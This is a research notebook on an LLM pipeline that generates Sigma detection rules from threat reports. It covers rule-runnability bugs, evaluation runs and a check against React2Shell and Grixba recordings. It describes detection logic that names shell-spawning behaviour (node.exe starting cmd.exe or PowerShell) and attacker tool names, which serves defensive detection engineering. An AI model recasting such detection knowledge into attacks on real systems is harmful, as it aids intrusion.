## 2026-11-09 — Change 54 real-attack check planned, run before the long run (user)

**Order:** the user moved the real-attack check of the Change 54 plan before the interleaved run (today). Nothing in
that run's measures changes.

- **Cases:** React2Shell (CVE-2025-55182; corpus case `271de298`, the Windows gold rule, which has SigmaHQ's
  recording) and Grixba (`af688c76`, with its recording). Neither is in the 42 tuning cases or was used to design
  Change 54.
- **Arms:** A = `main`, B = the branch at `9e053d9`; the same day, one after the other; page and PoC snapshots, no web
  search; one run each.
- **The check:** each arm's rules for the case run on its recording, each rule on its own, with Zircolite (validated,
  R11.3) and Hayabusa (validated, R12.2); the expert rule too. A committed tool, tests first.
- **Reading, fixed now: caught** = at least one of the arm's rules matches at least one event the expert rule matches
  (Zircolite; Hayabusa as a cross-check). Also shown: each rule's other matched events and the rules that cannot run.
- **Disclosed:** React2Shell's input pages include the Node.js child-process documentation and a gist by the expert
  rule's author; they mention spawning, `cmd.exe` and PowerShell many times but hold no Sigma rule (not flagged by the
  contamination check). They point at child processes for both arms alike. One run per arm on two reports: a
  demonstration, not a rate.

## 2026-11-09 — Change 54 real-attack check `[DEMO]`: the footprint did not decide either catch; rules that cannot run did, and our validity score calls them valid

Runs: arm A (`main`) and arm B (branch `9e053d9`), React2Shell (`271de298`) and Grixba (`af688c76`), CITABLE (arm B's
Grixba case stopped once on a timeout of the analysis call, its row not written; rerun, as the harness asks). Tool
`eval/rules_on_recording.py` (`c9191c9`; `--before-review` added after the first reading, `105f43a`, post-hoc).
Local rows: `eval/results/c54check_{A,B,recordings,recordings_before_review}.jsonl`. Each expert rule matches 1 event
of its recording (Zircolite and Hayabusa agree on every rule that ran).

**As planned (final rules):** React2Shell, caught by neither (A 3 rules, B 2); Grixba, caught by B (its rule 5,
`GT_NET.exe`/`GRB_NET.exe` started, on the expert's event, nothing else), not by A (10 rules). So B 1 of 2, A 0 of 2.

**Why, from the rules themselves:**
- **Grixba:** A wrote the same rule as B's rule 5 (`GT_NET.exe`, `netscan.exe`), but its condition names a selection
  that does not exist (`condition: selection`, the selection is `selection_img`), so it cannot run. The difference is
  that slip, not the footprint (B's footprint does not mention these tools).
- **React2Shell:** A's rule 3, as written before review, is the expert's logic (`ParentImage` ending in `node.exe`,
  `Image` ending in `powershell.exe` or `cmd.exe`) and matches the expert's event; **review changed its condition from
  `all of selection_*` to `all of selection_ *`**, which cannot run. B's footprint was right ("node.exe starts" the
  command), and its rule has the parent and the child, but ANDs a selection for `node.exe` itself, which no single
  event can meet.
- **Review broke 4 of the 24 rules of these 4 runs** the same way (`selection_*` became `selection_ *`: A's React2Shell
  rules 2 and 3, B's Grixba rules 1 and 3). Post-hoc, rules before review: A catches React2Shell, B Grixba.
- **Our validity score calls them valid.** pySigma rejects both conditions when it parses them (`SigmaConditionError`:
  `Expected end of text, found '*'`; `Detection 'selection' not defined`), but `score_validity` (S1) gives
  `parses: True`: it loads the rule without parsing its condition. The review stage's own check also passed them.

**Reading:** a demonstration (2 reports, one run each), not a rate. It does not show the footprint helping: neither
difference came from it. It shows a defect that matters more: **rules that cannot run**, from review and from
generation, counted as valid by S1 and by the pipeline's own check. So S1's near-1.0 values so far overstate how many
rules can run (by how much is not measured yet). Change 54 stays on its branch, not run, not merged.

## 2026-11-09 — Measure planned (user): how often our rules cannot run, before and after review, in the past runs (offline, post-hoc)

**Why:** the real-attack check (entry above) found rules that pySigma cannot run counted as valid by S1, and review
breaking rules. The user asked to measure it. Offline, on committed result files; no new model calls. Post-hoc by
nature (the runs are done); labelled so, and no earlier result is changed.

**A rule runs** when pySigma loads it (`SigmaCollection.from_yaml`, as S1 does) **and every condition parses**
(`parsed_condition[i].parse()`, which S1 skips). It is a lower bound on the rules that cannot run: a conversion can
also fail for other reasons (an unsupported modifier, a field a backend cannot map), not counted here.

**Counted, per run:**
- final rules that cannot run; first rules that cannot run among those S1 counts as valid (S1 corrected = the share of
  first rules that run); cases whose first rule cannot run but whose log source S3 counts as right.
- for the runs that saved the rules before review (`pipeline.pre_review_rules`, since Change 42): rules that cannot
  run before review; rules **broken by review** (the rule at the same position ran before review and not after, when
  review kept the number of rules) and **fixed by review** (the reverse); cases where review changed the number of
  rules, apart.

**Runs:** every committed result file with at least 40 rows, each reported on its own; the 12 that saved the rules
before review (`c42A/B/C`, `c45A/B`, `c48A/B`, `c50`, `c51`, `c53`, `web_tuning60`, `q36think`; the last on another
model) also give the review counts. All cases, and the Windows/Linux scope apart. A committed tool, tests first.

## 2026-11-09 — Result (post-hoc): about one rule in seven cannot run, almost all broken by review; review broke 382 rules and fixed none in the 12 runs that saved the rules before review

Tool `eval/runnable_rules.py` (`d3966aa`) under the plan above; summaries committed as
`eval/results/runnable_rules_all.json` and `eval/results/runnable_rules_windows_linux.json`. 45 runs.

- **Review breaks rules and fixes none.** In the 12 runs that saved the rules before review (since Change 42): 2,889
  rules before review, 67 of which could not run; **review broke 382 and fixed 0** (rules compared by position; in 4
  cases review changed the number of rules, not compared). Without the run on qwen3.6: 373 broken of 2,635.
- **The cause, in the reference run `c53_tuning60`:** 38 of its 265 final rules cannot run; **34 of the 38 have the
  stray space review writes** (`all of selection_ *`), 2 have another condition error, 2 do not load. Before review, 1
  of its 271 rules could not run. The review prompt holds no such example; the space comes from the review model.
- **S1 overstates it.** `c53_tuning60`: S1 0.983 as recorded, **0.783 corrected** (the share of first rules that run);
  12 first rules S1 counts as valid cannot run, and 6 of them still get S3's credit for the right log source. On the
  Windows/Linux cases: 1.000 → 0.786. Across the 45 runs, **1,627 of 10,401 final rules cannot run**, and S1 corrected
  is lower than recorded in every run, by 0.017 (baseline v1 and v2, the qwen3.6 run) up to 0.250 (`c42C`).
- **When it grew:** the runs before Change 42 did not save the rules before review, so the share broken by review
  cannot be told for them. Baselines v1 and v2 lose 0.017 each; from Change 36 on, S1 corrected is 0.68–0.88. Not
  explained here.

**Reading** (post-hoc, on existing rows; no earlier result changes): **about one rule in seven of ours cannot run,
almost all because the review step breaks them, and review fixes none.** The agreement scores count such a first rule
as a rule; the real-log tests already showed these rules as unable to run, never as 0 matches. Disclosed in CH6
§6.4.12 and CH7 61. Next, the user decides: a change so that every rule runs.

## 2026-11-09 — Change 55 planned (approved by the user): every rule must run; and Change 54's run plan revised to a three-arm session

**Why:** the measure above. The review stage already checks the rules it receives (`validate_rule_text`: load,
condition resolution, pySigma's validators), but **never checks the rules the model returns**: they become the final
rules as they come. Review broke 382 rules and fixed none in the 12 runs that saved both.

**The change:**
1. After the model's review, code checks each returned rule with the same `validate_rule_text`.
2. A returned rule that fails while the rule before review at the same position passed: **the rule before review is
   kept**; review's change to it is dropped and recorded (which rule, the error). If review changed the number of
   rules and any returned rule fails, all the rules from before review are kept.
3. No new model call; prompts, generation and review's other changes unchanged.
4. **S1r** ("the first rule runs": it loads and its condition parses) next to S1, computed from the saved rules, so it
   applies to old runs too.

**Measures, fixed now:**
- **Step 1, offline (a simulation, labelled so):** the change's rule applied to the saved rows of the 12 runs that
  kept the rules before review; per run, final rules that cannot run, S1r, S3u and S5u, paired with the recorded
  values. Exact for the revert itself; the coverage-directed regeneration after review may behave differently live.
- **Step 2, live:** a 2-case check, then **one session, three arms interleaved one case at a time** on the 42
  Windows/Linux tuning cases: A = `main`, B = `main` + Change 55, C = B + Change 54 (its branch brought onto Change
  55). About 6–7 hours, one request at a time; `summarise` CITABLE for each arm.
- **Keep Change 55 if** (B against A, paired): fewer final rules that cannot run, S1r higher, and no gated score (S3u,
  S5u, S1) lower with its 95% CI entirely below 0.
- **Change 54's plan is revised before its run:** its measures and keep rule stay as fixed (M2 must rise; no harm),
  but they are read **C against B**, so that Change 54 is measured on a pipeline that no longer breaks its own rules.
- **Real-attack check after the run:** React2Shell and Grixba through A, B and C; their rules on the recordings
  (`eval/rules_on_recording.py`), caught as defined before.

**Order:** tests first and the change offline; step 1; the branch of Change 54 brought onto Change 55; the 2-case
live check; the three-arm session (in the user's Terminal panel); the measures; the user decides on both changes.

## 2026-11-09 — Change 55 built offline, on branch `change55-rules-must-run` (`bd54e8a`); S1r on `main` (`41642bd`)

As planned (entry above). **On `main`:** S1r ("the first rule runs") in `compare_runs`, `compare_arms` and
`summarise`, from the saved rules (`c53_tuning60`: S1 0.983, S1r 0.783, the same as the measure); the harness keeps
`review_reverted` in each row. **On the branch:** `keep_runnable` in the review stage: each rule the model returns is
checked with the same `validate_rule_text` as the rules it receives; a returned rule that fails while the rule before
review at the same position passed is replaced by the rule before review, without review's changes to it; if review
changed the number of rules and any returned rule fails, every rule before review is kept; a returned rule that fails
where the rule before review failed too stays as review wrote it. Reverts recorded (`optimization.reverted`;
`review_reverted` in the analysis record). No new model call. Tests first: 4 on `main`, 7 on the branch; suite
1,089 pass on the branch. **Next:** step 1, the offline simulation on the 12 saved runs.

## 2026-11-09 — Change 55, step 1 (a simulation on saved rows): almost every rule that could not run runs again, S1r rises by about 0.2, agreement unchanged

Tool `eval/simulate_keep_runnable.py` on the branch (`1fe2f55`, tests first): the change's own `keep_runnable` applied
to the 12 runs that saved the rules before review; both sides scored with today's scorer. Summaries committed as
`eval/results/c55_simulation_all.json` and `..._windows_linux.json`. **A simulation:** exact for the revert itself;
the coverage-directed regeneration after review may behave differently live (not simulated).

- **Reference run `c53_tuning60`:** 37 rules reverted; rules that cannot run **38 → 1**; **S1r 0.783 → 0.983 (+0.200,
  95% CI [+0.100, +0.300])**; S3u 0.400 and S5u 0.306, unchanged. Windows/Linux: 30 → 0; S1r 0.786 → 1.000 (+0.214,
  [+0.095, +0.357]); S3u and S5u unchanged.
- **The 11 runs on qwen3-coder:** S1r rises in every one, by +0.067 (`c45B`, a partial web run) to +0.283 (`c42C`),
  10 of them with a CI above 0; the rules that cannot run fall to 0–9 per run. S3u and S5u move by at most 0.017 either
  way, every CI including 0.
- **The run on qwen3.6:** 37 → 28; most of its rules that cannot run come from rule writing, not review, so the change
  helps it less (S1r +0.050, CI [0.000, +0.117]).

**Reading:** on saved rows the change does what it is for: almost every rule review broke runs again, and no
agreement score moves, because those scores already counted a rule that loads, runnable or not. Its gain shows only
where a rule must run: S1r here, the real-log tests in the live session. The live session (step 2) checks this without
the simulation's limit.

## 2026-11-10 — The three-arm session (Change 55, Change 54): checkouts, live check, a harness fix, and the start

**Checkouts** (detached worktrees outside the repository, `Desktop/Projects/SigmaAssistant-arms/`, removed after the
run): A = `main` at `bf73798`; B = Change 55 at `1fe2f55` (the change `bd54e8a` and its simulation tool); C = Change
55 plus Change 54, branch `change54-on-55` at `185e02f` (Change 54's two commits applied on Change 55; 1,112 tests
pass). All three run through today's harness (`run_eval.py --code <checkout>`), so harness, page snapshots and scorer
are the same for each.

**Live check** (the first 2 of the 42 cases per arm; local files `eval/results/c55live_*.jsonl`, not results): A and B
CITABLE. **C stopped:** its analysis prompt on CVE-2024-35250 was 30,131 tokens, over the 30,000-token ceiling of
Change 49. Run directly, such a request is refused and recorded as a finding; through `--code` the replay of the
worker's calls dropped the `refused` flag, so it counted as a failed call and stopped the run. **Fixed** (`bd5c6c8`,
test first): the replay keeps `refused` (and `cut_tail`, `thinking_allowed`). Rerun of C: CITABLE; the same case's
analysis prompt was again over the ceiling (30,159 tokens), so that case had no analysis; footprints in both cases.
Arms A and B were under the ceiling on that case. Refused requests are counted per arm in the session.

**Session:** `run_session.sh` (outside the repository): the 42 Windows/Linux tuning cases, **one case at a time**,
rotating which arm goes first; each arm through `run_resilient` (it rebuilds the tunnel after a dropped connection);
**one request at a time** on the Spark (nothing runs in parallel). Started in the user's Terminal panel under
`caffeinate -i`. About 7–8 hours (start-up about 30 s per arm per case, measured in the live check). Outputs:
`eval/results/c55c54_A-main.jsonl`, `c55c54_B-change55.jsonl`, `c55c54_C-change55-54.jsonl`. If it stops, the same
command resumes it.

## 2026-11-08 (evening, EST) — Date note on the entries above

The entries headed **2026-11-09**, from the Change 54 live check on, were written on the evening of 2026-11-08 local
time (EST), which was already 2026-11-09 in UTC. The entry headed **2026-11-10** (the three-arm session) was written the
same evening; no clock read 2026-11-10, so that heading is wrong. The entries stay as written; their content and order
are right. The session started at 22:38 EST on 2026-11-08.

## 2026-11-09 (morning, EST) — The three-arm session finished but is not cited: the checkouts had no tokenizer, so every arm counted tokens as characters / 2; harness fix, rerun tonight (user)

**What ran:** `run_session.sh`, 22:38:58 to 05:04:44 EST (6 h 26 min): 42 of 42 cases per arm, 126 single-case runs,
0 failed; web search returned 0 sources in all 126. Local files `eval/results/c55c54_{A-main,B-change55,C-change55-54}.jsonl`
and `SigmaAssistant-arms/session.log`, kept as a record; not results.

**Gates** (`summarise --scope windows-linux`): B CITABLE. A and C NOT CITABLE, each with one case under 30 s, the same
one (Shai-Hulud, `efd2eb09`): its rule-writing request was refused at the ceiling twice (the writing and the
regeneration; counted 50,795 in A, 50,415 in C), so the case ended in about 15 s with no rules. B's rule-writing prompt
on that case counted 6,989.

**Why:** every run's log says `No tokenizer file at <checkout>/data/tokenizer/qwen3-coder-tokenizer.json; counting
characters / 2` (126 of 126). Change 49's counter looks for the file next to its own code; `data/` is gitignored, so a
`git worktree` checkout has none. The worker runs in the main checkout, so the other data (retrieval index, SigmaHQ
rules) came from there, and the data files next to the code (log-source table, known services, ATT&CK ids) are tracked
and were present: the tokenizer was the only thing missing. Without it the counter does not stop (by design: its
estimate is stricter, never looser); it prints one line, not caught in the live check either (C's analysis prompt "over
the ceiling" at 30,131 there was the same counting). On a sample sentence the tokenizer counts 19 tokens; characters / 2
gives 43.

**Why only now:** the only earlier runs from another checkout are the May-vs-now reruns (2026-09-29, code `2ec05f6`),
from before Change 49 added the counter (2026-10-08); every run since was made in the main checkout. The harness fix
`bd5c6c8` (refusals kept in `--code` runs) came from the same first run of post-Change-49 code from another checkout.

**Refused requests (counted as characters / 2):** A 15 in 9 cases (4 of them rule writing), B 11 in 7 (0), C 17 in 11
(2). The same counting in every arm, but it falls on the longest prompts, and Change 54 makes prompts longer, so C
against B would be biased against Change 54.

**Descriptive only, not cited:** S1r (first rule runs) A 0.714, B 1.000, C 0.976 (n = 42 each; A's includes cases the
refusals left with no rules).

**Decision (user, today):** fix it and rerun the whole session tonight. Rerunning only the affected cases is not done
(it would choose cases by their outcome).

**Fix** (`9c2a2b9`, tests first, 1,089 pass): `run_eval` stops before its first case when the code it runs counts tokens
and its tokenizer file is missing or a link to nowhere (runs in the main checkout too), and says how to link the main
checkout's file. Checked by hand on a checkout without it: stopped with status 1, nothing written, no request sent. The
three checkouts now link the main checkout's file (outside the repository; their `git status` stays clean); each
checkout's own counter finds it and counts as `main` does.

**The rerun:** the same session (arms and commits, the 42 cases, one case and one request at a time, the measures and
keep rules of the 2026-11-09 entries above); outputs `eval/results/c55c54r2_*.jsonl`, log
`SigmaAssistant-arms/session2.log`.

## 2026-11-09 (evening, EST) — Audit of the pipeline (user asked), and a measure planned from it: rule health; definitions fixed before it reads the three-arm rerun

**The audit:** the user asked for an analysis of the whole project, its flaws and its prompts. All prompts and stages
were read and each suspected flaw was checked on the 42 Windows/Linux cases of `c53_tuning60.jsonl` with one-off
scripts. Its note and scripts are local (`thesis/AUDIT_2026-11-09.md`, `thesis/audit-2026-11-09/`); **its figures are
ad hoc and not cited**. What it points at, to be measured properly before anything is claimed: the number of rules
follows the number of tactics the attack-vector step lists; many candidate patterns sit in places no host log
records, and the coverage check asks for them; the coverage check reads the whole rule for "do not use" strings, not
its detection; most cases are regenerated and still carry the warnings afterwards; some saved pages hold no report
(a generic page of the site), and the agreement scores do not show it.

**Why a new measure:** every score so far compares the first rule with one expert rule (S3, S4, S5, S5v), or checks
that a rule loads (S1) and runs (S1r). The flaws above were found by looking at properties of **all** delivered rules
that need no expert rule. A committed tool makes them a second reading of every run, next to agreement and the
recorded attacks.

**The measure, fixed now** (`eval/rule_health.py`, tests first, offline, no model; reads saved rows, the saved pages
and `data/sigma`):

*Per rule* (each delivered rule; one that is not a YAML mapping is counted unreadable):
1. **runs**: it loads and its condition parses (`eval/runnable_rules.can_run`).
2. **log source known**: SigmaHQ's rules (the six rule folders of `data/sigma`: `rules`, `rules-emerging-threats`,
   `rules-threat-hunting`, `rules-dfir`, `rules-compliance`, `rules-placeholder`) hold a rule with the same category,
   or, for a rule without a category, the same product and service.
3. **fields SigmaHQ never uses with it**: the detection's field names (modifiers removed, exclusions included; the
   extraction of Change 28's table, `sigma_logsource.detection_fields`; case-sensitive) that no SigmaHQ rule with that
   log source uses (for a category: under any product). Judged only when 2 holds.
4. **values in the report**: of its detection values of at least 6 characters (S5v's extraction: exclusions left out,
   normalised), the share found in the text the stages read (`diagnose_detection.grounded`, GitHub bodies included).
5. **shape**: it has an exclusion (a selection named `filter…`, or a `not` in the condition); it uses a
   parent-process field (a field whose name starts with `Parent`); its level.

*Per case:*
6. rules delivered; tactics listed by the attack-vector step; regenerated (`generation_retried`); coverage warnings
   left after the last check.
7. **unlogged patterns used**: the attack-vector step's candidate patterns whose place (`where`) is `file_content`,
   `network_payload`, `request_body`, `response_body` or `response_header`, and that a detection value of some rule
   contains (the coverage check's own matching: lower-cased, `^$.*+?` stripped from the ends, backslashes removed;
   at least 3 characters); with the field each lands in.
8. **"do not use" hits**: each string the coverage check reported as used (`coverage_check.blacklist_violations`),
   counted as in a detection or only elsewhere in the rule (title, description, references…).
9. **generic page**: a saved page whose extracted text (not empty) is also saved for another URL with a different
   host or path (scheme, `www.`, query, fragment and a trailing slash ignored), over the cases of
   `eval/manifest.jsonl`. A case's generic share is the share of its input characters from such pages; a case at 1.0
   is a **candidate "no report" case**. Candidates are listed for the user to confirm by eye; no exclusion rule is
   set here.

*Per run:* counts and rates of 1–5 over all rules and over first rules, medians of 6, totals of 7 and 8, the list of
9; `--scope windows-linux` as the other tools.

**How it is read:** descriptive counts, side by side per run. On the three arms of the rerun it is an added reading,
defined after their plan and before their results; the keep rules of Changes 55 and 54 stay as fixed and do not
depend on it.

**What it does not say:** "SigmaHQ never uses this field with this log source" is not "invalid" (a valid field can be
unused); "not in the report" is not "wrong" (expert rules also use values the report lacks); a rule that passes
every item can still miss the attack. It measures whether a rule can work, not whether it does.

## 2026-11-09 (evening, EST) — Rule health built and read on `c53_tuning60` (post-hoc: the run is older than the measure)

**Built:** `eval/rule_health.py` (`4d74082`; `--list-generic` `886ae6c`; `--expert` `93a62a3`), tests first (34;
the suite 1,123 pass), offline. Its numbers reproduce the audit's one-off scripts except where the fixed definition
differs from them (the unlogged places leave `request_header` out; a pattern is compared with backslashes removed on
both sides).

**Read on `c53_tuning60`, the 42 Windows/Linux cases** (`--scope windows-linux --list-generic --expert`; summary
`eval/results/rule_health_c53_windows_linux.json`). Post-hoc and descriptive: the latest citable run of `main`'s
pipeline, made on 2026-10-17, before Changes 54 and 55.

| | all rules | first rules | the expert rules of the same cases |
|---|---|---|---|
| rules | 209 | 42 | 42 |
| run | 179 (0.86) | 33 (0.79) | 42 |
| log source SigmaHQ does not use | 0 | 0 | — |
| a field SigmaHQ never uses with that log source | 13 | 5 | 0 (by construction: they are in the reference) |
| have an exclusion | **0** | 0 | 5 |
| use a parent-process field | 11 (0.05) | 3 (0.07) | 8 (0.19) |
| values of 6+ characters in the report | 385/668 = 0.58 | 74/142 = 0.52 | 70/185 = 0.38 |
| level | high 176, medium 25, critical 8 | high 40, critical 2 | high 29, critical 10, medium 3 |

- **Rules per case:** median 4, max 12; tactics listed by the attack-vector step: median 4.5, max 12; rules ≥
  tactics in 39 of 42 cases.
- **Regeneration:** 26 of 42 cases; 25 of the 26 still carry coverage warnings afterwards; 36 of 42 cases end with
  coverage warnings.
- **Candidate patterns:** 143; **56 from places no log records** (file content, network payload, request or
  response body, response header); **32 of those used by a rule anyway**, landing in: `CommandLine` 12, `Image` 5,
  `TargetFilename` 2, `ImageLoaded` 1, `cs-uri-query` 1 (from file content); `DestinationHostname` 5, `url` 3 (from
  a network payload); `cs-uri-query` 3, `request_body` 4 (from a request body).
- **"Do not use" hits reported by the coverage check:** 13; **2 in a detection, 11 only elsewhere** in the rule
  (title, description, references).
- **The 13 rules with a field SigmaHQ never uses:** 11 are on `webserver` or `network_connection`
  (`request_body` 5, `url` 4, `request_uri` 3, `request_method` 2, `RequestUri`, `UserAgent`…); one each on
  `process_creation` (`TokenElevationType`) and `dns_query` (`Query`).

**Generic pages** (over the 303 cases of `eval/manifest.jsonl`): **31 cases have input from a page whose text is
also saved for a different page; for 19 it is their whole input.** The pages' own titles: "Mandiant Cybersecurity
Consulting | Google Cloud" (the old Mandiant and FireEye blog addresses), "Cyber Security Research | NCC Group",
"Safety - The AI Development Security Platform", "Assetnote is now part of Searchlight Cyber". In the 42: four whole
(UNC4841 SEASPY, Maze, MuddyWater, Shai-Hulud curl) and one at 73% (Zoho ManageEngine CVE-2020-10189). **Candidates:
the user confirms them by eye; no case is excluded and no score is changed here.** As recorded in the run's rows,
the four got 2, 12, 2 and 3 rules; the first rule's log source is right in two (Maze, MuddyWater) and its
detection-field F1 is 0.00, 0.80, 0.67 and 1.00 (SEASPY, Maze, MuddyWater, Shai-Hulud).

**What this says, and what it does not:**
- Our rules take more of their values from the report than the experts' do (0.58 against 0.38); they have no
  exclusions and seldom name the parent process. This is form, not detection.
- The coverage check's "do not use" hits are mostly outside the detection (11 of 13), yet any hit regenerates all the
  rules with the instruction to remove the string from the detection. A check that reads only the detection would be
  a bug fix; not made here.
- Patterns from places no log records are asked for by the same check (half of all patterns unused → regenerate),
  and more than half of them end up in a rule. Whether a rule holding one can match is not measured; file content
  matched against `CommandLine` is the plain case where it cannot.
- A page with no report still gets rules, and agreement with the expert rule does not show it.
- One run, read after the fact. The same reading on the three arms of the rerun is the first one planned before
  the results.

**Next (the user decides):** the audit's proposals, in its note: fix the check and the smaller bugs on their own
branch; then one change to what the rule writer is asked for (rules for what the report shows, where a log can see
it); the confirmation by eye of the 19 candidates and a rule for them.

## 2026-11-10 — The three-arm rerun: Change 55 and Change 54 both meet their keep rules; all three arms CITABLE

**The session:** 2026-11-09 22:57:42 to 2026-11-10 06:26:33 EST (7 h 29 min), 126 runs, one case and one request at a
time, no relaunch. Preflight passed before the start. The log holds no "No tokenizer file" note; **no request was
refused at the ceiling in any arm** (the first session: A 15, B 11, C 17). Arms: A `main` `bf73798`, B Change 55
`1fe2f55`, C Change 55 + 54 `185e02f`. `summarise --scope windows-linux`: **CITABLE for all three** (every gate
passes, 42 rows each). Rows: `eval/results/c55c54r2_{A-main,B-change55,C-change55-54}.jsonl`.

| | A | B | C |
|---|---|---|---|
| S1 | 0.976 | 1.000 | 1.000 |
| S1r (first rule runs) | 0.714 | 1.000 | 1.000 |
| S3 (of rules that parse) | 16/41 = 0.390 | 15/42 = 0.357 | 16/42 = 0.381 |
| S5 | 0.287 | 0.266 | 0.225 |
| rules per case | 4.60 | 4.79 | 4.74 |
| seconds per case | 192.9 | 163.8 | 192.3 |

Chance on the scope: S3 0.278, S5 0.234. No arm's S3 is above chance at p < 0.05 (p = 0.079, 0.165, 0.096), as
before (CH7 59); **C's S5 (0.225) is at chance.**

**Change 55, B against A** (`compare_arms`, `runnable_rules`; summary `runnable_rules_c55c54r2.json`):
- Final rules that cannot run: **A 39 of 193, B 1 of 201.** Review broke 37 of A's and none of B's; in B the check
  reverted 31 rules in 13 cases to the rule before review. B's one rule could not run before review either.
- S1r: **A 30 of 42, B 42 of 42** (the same 42 cases, so 12 cases only B, none only A).
- No harm: S3u −0.024, 95% CI [−0.095, +0.048]; S5u −0.014 [−0.094, +0.068]; S1 +0.024 [0.000, +0.071]. Also S5vu
  −0.016 [−0.046, +0.012].
- Cost: 29 seconds less per case (CI [−67, −2]) and 3,615 tokens less ([−7,133, −242]).
- **Keep rule (fixed 2026-11-09): met.** Fewer rules that cannot run, S1r higher, no gated score lower with its CI
  entirely below 0.

**Change 54, C against B** (`eval/footprint_measures.py`, `1ca4411`, built before the rules were read; summary
`footprint_measures_c55c54r2_C_vs_B.json`):
- M1: a footprint step on SigmaHQ's table in **41 of 42** cases; 108 steps, all on the table (`starts` 46, `writes`
  27, `changes` 14, `loads` 12, `connects` 8, `other` 1).
- **M2: cases with a rule using `ParentImage` or `ParentCommandLine`: B 10, C 23** (14 only C, 1 only B; exact
  McNemar p = 0.001). The measure that had to rise rose.
- M3: a rule in the log source of a step: 41 of 41. Of the 40 cases with a `starts` step, **23 have a rule with a
  parent-process field** (the same 23 when the rule must be in that step's own log source). 17 do not follow it.
- No harm: S3u +0.024 [0.000, +0.071]; S5u −0.041 [−0.124, +0.037]; S1 unchanged. Also S5vu −0.012 [−0.041,
  +0.013]; S4 −0.017 [−0.100, +0.038].
- Cost: 4,640 tokens more per case ([+614, +8,787]); 29 seconds more ([−1, +66]).
- Descriptive: rules that treat a module as a program: B 4 in 3 cases, C 2 in 2.
- **Keep rule (fixed 2026-11-08): met.** M2 rises and no gated score is lower with its CI entirely below 0.
- **To disclose with it:** agreement did not rise. S5 falls to chance level (not significantly), and a parent field
  in a rule does not say that the parent is the right one: the two live checks of 2026-11-09 saw wrong parents. What
  M2 shows is that the rule writer now follows the footprint in most cases; whether the rules detect more is for
  the real-attack check and later recordings.

**Rule health on the three arms** (`eval/rule_health.py --expert`; the reading defined on 2026-11-09 before these
results; summary `rule_health_c55c54r2.json`):

| | A | B | C | experts |
|---|---|---|---|---|
| rules | 193 | 201 | 199 | 42 |
| run | 154 | 200 | 199 | 42 |
| not readable as YAML | 3 | 0 | 0 | 0 |
| a field SigmaHQ never uses with that log source | 12 | 8 | 8 | 0 |
| have an exclusion | 2 | 2 | 1 | 5 |
| use a parent-process field (any `Parent…`) | 6 | 13 | **38** | 8 |
| the same, first rules | 3 | 4 | 11 | 8 |
| values (6+ characters) in the report | 0.67 | 0.64 | 0.60 | 0.38 |
| level `high` | 167 | 168 | 184 | 29 |
| rules ≥ tactics listed (cases) | 35 | 39 | 34 | — |
| regenerated (still with warnings) | 28 (25) | 23 (21) | 28 (27) | — |
| cases ending with coverage warnings | 35 | 36 | 36 | — |
| patterns from places no log records (used by a rule) | 52 (38) | 58 (37) | 48 (27) | — |
| "do not use" hits (in a detection) | 13 (1) | 17 (3) | 17 (0) | — |

- What Changes 55 and 54 were meant to change, changed: rules run; parent-process fields are six times as frequent
  in C as in A.
- **What the audit pointed at is unchanged by both**, in a run made after the measure was defined: about two cases
  in three are regenerated and almost all still carry the warnings; of the 47 "do not use" hits in the three arms, 4
  are in a detection; most patterns from places no log records are used anyway; the rules have almost no exclusions;
  more than four rules in five are `high`. The four candidate "no report" cases are the same in every arm.

**Decision (the user's):** merge Change 55 and Change 54 into `main`. The real-attack check (React2Shell and Grixba
through A, B and C) follows in its own entry.

## 2026-11-10 — Changes 55 and 54 merged into `main` (user); the real-attack check waits for a free Spark

**Merged (the user's decision, after the rerun's result above):** `ae879b0`, a merge of `change54-on-55` (`185e02f`:
Change 55 `bd54e8a`, its simulation tool `1fe2f55`, Change 54 `cf9c995` with the clarified wording). No conflict.
`main`'s `backend/` is now byte-identical to arm C of the rerun, so C's rows are `main`'s pipeline. The suite: 1,163
tests pass. The branches `change55-rules-must-run`, `change54-host-footprint` and `change54-on-55` stay; the three
checkouts in `SigmaAssistant-arms/` stay until the real-attack check is done.

**The real-attack check is not done.** It started at 09:48 EST (React2Shell and Grixba through A, B and C, one after
the other). A's React2Shell case finished (109 s, 3 rules; `eval/results/c55c54r2_check_A-main.jsonl`). Its Grixba
case then stalled: three relaunches after timed-out calls, and one attack-vector call of about 10 minutes. The cause
is on the server: **another user's model (`glm-4.7-flash`) was running on the Spark**, which keeps one model loaded,
so the two models evicted each other and every request of ours waited for a reload. Our run was stopped at 10:38, to
leave the shared server alone; nothing was written for the unfinished case. To resume when the Spark is free: the
same command, which skips the finished case. No reading of any rule was made.

## 2026-11-10 — Change 57 planned (the user: "fix them"): the pipeline's own checks and plumbing do what they say

**Why:** four bugs the audit found, confirmed on the rerun's rows by `rule_health` (entry above) and by reading the
code. None is a new idea about rules; each is code that does not do what its own comment says.

**The change (four parts, one branch, tests first):**
- **a. The "do not use" check reads the detection.** `coverage_gap_check` searches each listed string in the whole
  rule text, so a string in a title, description or reference counts as "used as a detection criterion" and forces
  the regeneration (47 hits in the rerun's three arms, 4 in a detection). It will search the rules' detections only
  (the names and values of their selections); a rule that is not readable YAML is searched whole, as now.
- **b. Candidate patterns are compared with backslashes alike.** The same check removes the backslashes from the
  pattern and not from the rule, so a pattern holding a Windows path is found only when the rule writes it without
  them (arm C: 30 patterns hold a backslash, the check finds 8). Both sides will be compared without backslashes.
  **Not changed here:** where a pattern may be found (still the whole rule) and the initial-access test; they
  belong to the next change, which redefines what the check asks for.
- **c. An attack-vector answer that is not valid JSON keeps what it finished.** Today the stage falls back to an
  empty vector and the pipeline goes on without its anchor (1 of 42 cases in each arm). A second request is no
  remedy: an identical prompt gets the identical answer (CH7 51). The stage will keep the complete fields before
  the error (Change 52's `salvage_json`, on the text up to the error) and record which; with nothing complete, the
  empty vector as now.
- **d. The PoC step reads the linked GitHub code first.** It takes the first 5 pieces of code, page blocks first, so
  a page with 5 or more blocks pushes out the linked files, which no other step reads. Order becomes: linked
  GitHub files and gists, then the page's blocks; the limits (5 pieces, 2,000 characters each) stay.
- **Recorded, measurement only:** the rules of the first answer when a case is regenerated (`first_pass_rules`) and
  why it was regenerated (`regeneration_reason`: validation errors, or which coverage trigger).

**Not in this change:** a page with no report (the audit's B4). It is not a bug in code: the attack-vector step's
confidence does not single those cases out (0.3, 0.3, 0.6 and 0.65 on the four candidates), so the model must be
asked the question, and that is a change of its prompt with its own measure. Proposed separately.

**Measures, fixed now:**
- **Offline, exact (no model):** d: of the tuning cases with linked GitHub code in the saved pages, those where the
  PoC step's snippet list holds it, before and after (the audit's one-off count: 3 of 7 before).
